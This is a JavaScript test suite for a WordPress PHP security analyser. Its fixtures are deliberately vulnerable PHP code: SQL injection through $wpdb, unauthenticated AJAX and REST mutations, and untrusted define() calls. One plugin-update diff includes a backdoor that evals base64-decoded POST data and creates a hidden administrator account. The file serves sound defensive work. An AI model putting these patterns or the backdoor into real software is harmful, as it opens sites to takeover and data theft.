'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const { tokenizePhp } = require('../src/core/ast-php-lexer');
const { analyzePhpWordPress, auditPhpPluginUpdateDiff } = require('../src/core/ast-php');

describe('PHP AST/CFG WordPress Security Prover (Wave 2.3)', () => {
  it('catches multi-line and interpolated $wpdb SQL injection from $_GET/$_POST', () => {
    const vulnPhp = `<?php
function fetch_customer() {
  global $wpdb;
  $user_id = $_GET['id'];
  $sql = "SELECT * FROM {$wpdb->prefix}orders WHERE user_id = $user_id";
  $rows = $wpdb->get_results($sql);
  $wpdb->query("DELETE FROM wp_logs WHERE tag = '" . $_POST['tag'] . "'");
  return $rows;
}
`;
    const res = analyzePhpWordPress(vulnPhp, 'orders.php');
    assert.strictEqual(res.ok, false);
    const sqli = res.findings.filter((f) => f.rule === 'wp-php:wpdb-sqli');
    assert.strictEqual(sqli.length, 2, `expected 2 SQLi hits, got ${JSON.stringify(res.findings)}`);
  });

  it('control: stays quiet on $wpdb->prepare(), absint()/intval(), and comments', () => {
    const safePhp = `<?php
// $wpdb->query("SELECT * FROM wp_users WHERE id = " . $_GET['id']);
function fetch_customer_safe() {
  global $wpdb;
  $id = absint($_GET['id']);
  $safe_sql = $wpdb->prepare("SELECT * FROM wp_orders WHERE user_id = %d AND tag = %s", $id, $_POST['tag']);
  $wpdb->get_results($safe_sql);
  $wpdb->query("SELECT * FROM wp_orders WHERE id = " . intval($_REQUEST['order']));
}
`;
    const res = analyzePhpWordPress(safePhp, 'orders-safe.php');
    assert.strictEqual(res.ok, true, `unexpected findings: ${JSON.stringify(res.findings)}`);
    assert.deepStrictEqual(res.findings, []);
  });

  it('catches unauthenticated wp_ajax_nopriv_* state mutations without nonce or capability checks', () => {
    const vulnAjax = `<?php
add_action('wp_ajax_nopriv_reset_site_settings', 'gt_reset_settings');
function gt_reset_settings() {
  update_option('site_mode', $_POST['mode']);
}
`;
    const safeAjax = `<?php
add_action('wp_ajax_nopriv_submit_lead', 'gt_submit_lead');
function gt_submit_lead() {
  check_ajax_referer('gt_lead_nonce', 'nonce');
  update_option('last_lead_at', time());
}
`;
    const vulnRes = analyzePhpWordPress(vulnAjax, 'ajax-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:unauth-ajax-mutation'));

    const safeRes = analyzePhpWordPress(safeAjax, 'ajax-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('catches register_rest_route() with __return_true on POST/DELETE but allows read-only GET', () => {
    const vulnRest = `<?php
register_rest_route('acme/v1', '/settings', array(
  'methods' => 'POST',
  'callback' => 'acme_save_settings',
  'permission_callback' => '__return_true',
));
`;
    const safeRest = `<?php
register_rest_route('acme/v1', '/public-catalog', array(
  'methods' => 'GET',
  'callback' => 'acme_get_catalog',
  'permission_callback' => '__return_true',
));
`;
    const vulnRes = analyzePhpWordPress(vulnRest, 'rest-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:rest-open-permission-callback'));

    const safeRes = analyzePhpWordPress(safeRest, 'rest-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('detects supply-chain backdoors newly introduced in plugin updates', () => {
    const v1 = `<?php
function acme_plugin_init() {
  add_filter('the_content', 'acme_format');
}
`;
    const v2Trojan = `<?php
function acme_plugin_init() {
  add_filter('the_content', 'acme_format');
  if (isset($_POST['x'])) { eval(base64_decode($_POST['x'])); }
  $u = wp_create_user('svc_sync', 'p', 's@example.test');
  $user = new WP_User($u);
  $user->set_role('administrator');
}
`;
    const diffRes = auditPhpPluginUpdateDiff(v1, v2Trojan, 'acme-plugin.php');
    assert.strictEqual(diffRes.ok, false);
    assert.ok(diffRes.findings.some((f) => f.kind === 'eval-dynamic-payload'));
    assert.ok(diffRes.findings.some((f) => f.kind === 'hidden-admin-user-creation'));

    const cleanDiff = auditPhpPluginUpdateDiff(v1, v1 + '\n// harmless comment\n', 'acme-plugin.php');
    assert.strictEqual(cleanDiff.ok, true);
  });

  it('tokenizes large PHP files in strictly linear time', () => {
    const big = '<?php\n' + '  $x = "hello world";\n'.repeat(3000) + '?>';
    const start = Date.now();
    const tokens = tokenizePhp(big);
    const elapsedMs = Date.now() - start;
    assert.ok(tokens.length > 10000);
    assert.ok(elapsedMs < 500, `expected linear tokenization under 500ms, took ${elapsedMs}ms`);
  });

  it('heredoc: catches tainted variable interpolation (including PHP 7.3+ indented closing labels) and stays quiet when sanitized', () => {
    const vulnHeredoc = `<?php
function fetch_by_heredoc() {
  global $wpdb;
  $user_id = $_GET['id'];
  $sql = <<<SQL
    SELECT * FROM wp_users WHERE id = $user_id
  SQL;
  $wpdb->query($sql);

  $wpdb->get_results(<<<"QUERY"
    SELECT * FROM wp_orders WHERE tag = '{$_POST['tag']}'
    QUERY);
}
`;
    const vulnRes = analyzePhpWordPress(vulnHeredoc, 'heredoc-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    const sqli = vulnRes.findings.filter((f) => f.rule === 'wp-php:wpdb-sqli');
    assert.strictEqual(sqli.length, 2, `expected 2 heredoc SQLi hits, got ${JSON.stringify(vulnRes.findings)}`);

    const safeHeredoc = `<?php
function fetch_by_heredoc_safe() {
  global $wpdb;
  $user_id = absint($_GET['id']);
  $sql = <<<SQL
    SELECT * FROM wp_users WHERE id = $user_id AND literal = \\$raw_ignored
  SQL;
  $wpdb->query($sql);

  $prepared = $wpdb->prepare(<<<"QUERY"
    SELECT * FROM wp_orders WHERE tag = %s
    QUERY, $_POST['tag']);
  $wpdb->get_results($prepared);
}
`;
    const safeRes = analyzePhpWordPress(safeHeredoc, 'heredoc-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('nowdoc: produces zero false positives on literal PHP code inside nowdocs and resumes lexing cleanly after closing label', () => {
    const safeNowdoc = `<?php
function render_docs_example() {
  $snippet = <<<'EOD'
    // Example vulnerable code inside documentation nowdoc — must NOT be tokenized as PHP!
    $wpdb->query("SELECT * FROM wp_users WHERE id = " . $_GET['id']);
    add_action('wp_ajax_nopriv_wipe', function () {
      update_option('site_url', $_POST['url']);
    });
    EOD_NOT_CLOSING
    ?> still inside nowdoc
  EOD;
  return $snippet;
}
`;
    const toks = tokenizePhp(safeNowdoc);
    const strTok = toks.find((t) => t.type === 'string' && t.value.includes('wp_ajax_nopriv_wipe'));
    assert.ok(strTok, 'expected nowdoc body to be emitted as a single string token');
    assert.deepStrictEqual(strTok.interpolatedVars, []);
    assert.ok(strTok.value.includes('?> still inside nowdoc'));

    const safeRes = analyzePhpWordPress(safeNowdoc, 'nowdoc-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);

    // Positive control: vulnerable query right after a CRLF nowdoc is still caught
    const vulnAfterNowdoc = '<?php\r\n'
      + '$doc = <<<\'EOD\'\r\n'
      + '$wpdb->query("SELECT * FROM wp_users WHERE id = " . $_GET[\'id\']);\r\n'
      + 'EOD;\r\n'
      + '$real_id = $_GET[\'real_id\'];\r\n'
      + '$wpdb->query("SELECT * FROM wp_users WHERE id = $real_id");\r\n';
    const vulnRes = analyzePhpWordPress(vulnAfterNowdoc, 'nowdoc-then-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    const sqli = vulnRes.findings.filter((f) => f.rule === 'wp-php:wpdb-sqli');
    assert.strictEqual(sqli.length, 1, `expected exactly 1 SQLi hit after nowdoc, got ${JSON.stringify(vulnRes.findings)}`);
  });

  it('PHP 8.4: handles asymmetric visibility and property hooks accurately for vulnerable and safe classes', () => {
    const vulnPhp84 = `<?php
#[\\AllowDynamicProperties]
class OrderRepository {
  public private(set) string $table = 'wp_orders';
  public protected(set) string $latestLookup {
    get {
      global $wpdb;
      $id = $_GET['order_id'];
      return (string) $wpdb->get_var("SELECT status FROM {$this->table} WHERE id = $id");
    }
    set(string $value) {
      $this->latestLookup = trim($value);
    }
  }
}
`;
    const vulnRes = analyzePhpWordPress(vulnPhp84, 'php84-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:wpdb-sqli'));

    const safePhp84 = `<?php
class SafeOrderRepository {
  public private(set) string $table = 'wp_orders';
  public protected(set) string $latestLookup {
    get {
      global $wpdb;
      $id = absint($_GET['order_id']);
      return (string) $wpdb->get_var($wpdb->prepare("SELECT status FROM wp_orders WHERE id = %d", $id));
    }
    set(string $value) => $this->latestLookup = sanitize_key($value);
  }
}
`;
    const safeRes = analyzePhpWordPress(safePhp84, 'php84-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('mixed HTML: ignores PHP-looking text in HTML/XML sections while catching SQLi in PHP blocks', () => {
    const safeHtml = `<?xml version="1.0" encoding="UTF-8"?>
<div class="docs">
  <pre>$wpdb->query("SELECT * FROM wp_users WHERE id = " . $_GET['id']);</pre>
  <h1><?= esc_html($heading) ?></h1>
</div>
<?php
$id = intval($_GET['id']);
$wpdb->get_row($wpdb->prepare("SELECT * FROM wp_posts WHERE ID = %d", $id));
?>
<footer>$wpdb->query($_POST['raw']);</footer>
`;
    const safeRes = analyzePhpWordPress(safeHtml, 'template-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);

    const vulnHtml = `<!doctype html>
<html><body>
  <p>Static HTML before PHP</p>
  <?= esc_html($title) ?>
  <?php
    global $wpdb;
    $slug = $_POST['slug'];
    $wpdb->query("DELETE FROM wp_posts WHERE post_name = '$slug'");
  ?>
</body></html>
`;
    const vulnRes = analyzePhpWordPress(vulnHtml, 'template-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:wpdb-sqli'));
  });

  it('foreach loop taint propagation: catches unsanitized $_COOKIE/$_POST loop values in $wpdb and stays quiet when escaped', () => {
    const vulnForeach = `<?php
class SessionLookup {
  public function find_user() {
    global $wpdb;
    foreach ((array)$_COOKIE as $k => $v) {
      if (preg_match('/session/i', $k)) {
        $name = preg_replace('/^([^|]+)\\|.+/', '$1', $v);
        break;
      }
    }
    if (isset($name) && $name) {
      return $wpdb->get_var("SELECT ID FROM wp_users WHERE user_login = \\"$name\\"");
    }
    return false;
  }
}
`;
    const vulnRes = analyzePhpWordPress(vulnForeach, 'foreach-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:wpdb-sqli'));

    const safeForeach = `<?php
class SafeSessionLookup {
  public function find_user() {
    global $wpdb;
    foreach ((array)$_COOKIE as $k => $v) {
      $name = preg_replace('/^([^|]+)\\|.+/', '$1', $v);
    }
    if (isset($name) && $name) {
      $name = esc_sql($name);
      return $wpdb->get_var("SELECT ID FROM wp_users WHERE user_login = \\"$name\\"");
    }
    $static = ['alpha', 'beta'];
    foreach ($static as $item) {
      $wpdb->get_var("SELECT ID FROM wp_users WHERE user_login = '$item'");
    }
    return false;
  }
}
`;
    const safeRes = analyzePhpWordPress(safeForeach, 'foreach-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('HTTP header sources & untrusted define(): catches tainted constant injection and allows validated/boolean defines', () => {
    const vulnDefine = `<?php
function read_req_headers() {
  $out = [];
  foreach ($_SERVER as $name => $val) {
    if (substr($name, 0, 5) === 'HTTP_') {
      $out[strtolower($name)] = $val;
    }
  }
  return $out;
}
$hdrs = read_req_headers();
define('APP_ROOT', $hdrs['http_x_root']);
$raw = getallheaders();
define('APP_CONTENT', $raw['X-Content-Dir']);
`;
    const vulnRes = analyzePhpWordPress(vulnDefine, 'define-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    const hits = vulnRes.findings.filter((f) => f.rule === 'wp-php:untrusted-define');
    assert.strictEqual(hits.length, 2, `expected 2 untrusted-define hits, got ${JSON.stringify(vulnRes.findings)}`);

    const safeDefine = `<?php
$hdrs = getallheaders();
define('APP_LIMIT', intval($hdrs['X-Limit']));
define('APP_DEBUG', isset($_GET['debug']));
define('APP_STRICT', $_GET['mode'] === 'strict');
define('APP_DIR', __DIR__ . '/includes');
`;
    const safeRes = analyzePhpWordPress(safeDefine, 'define-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });
});
